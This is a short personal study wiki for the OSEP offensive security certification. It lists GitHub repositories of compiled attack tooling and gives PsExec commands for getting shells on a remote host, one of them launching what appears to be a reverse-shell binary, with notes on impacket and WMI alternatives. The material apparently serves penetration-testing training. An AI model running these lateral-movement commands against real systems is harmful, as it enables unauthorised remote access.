Welcome to the OSEP wiki!

# Binaries references:
* https://github.com/A1vinSmith/Toolies/tree/master
* https://github.com/A1vinSmith/Ghostpack-CompiledBinaries
* https://github.com/A1vinSmith/PowerSharpPack <- May convert to .exe by following HTB/Outdated
* https://github.com/A1vinSmith/static-binaries
* https://github.com/A1vinSmith/static-binaries-1/tree/master

# Getting Shells
```cmd
Psexec64.exe -accepteula \rdc02.comply.com cmd
Psexec64.exe -accepteula \\rdc02.comply.com c:\windows\rs.exe
```

### 
If can't do psexec.exe, then do the impacket way.

Probably need the `impacket-getST` to setup ticket first. As in pen-300 17/18/CHL5.

Actually, I'd prefer doing impacket way. `Invoke-WMIMethod` if still not working. Pentest notebook has it.
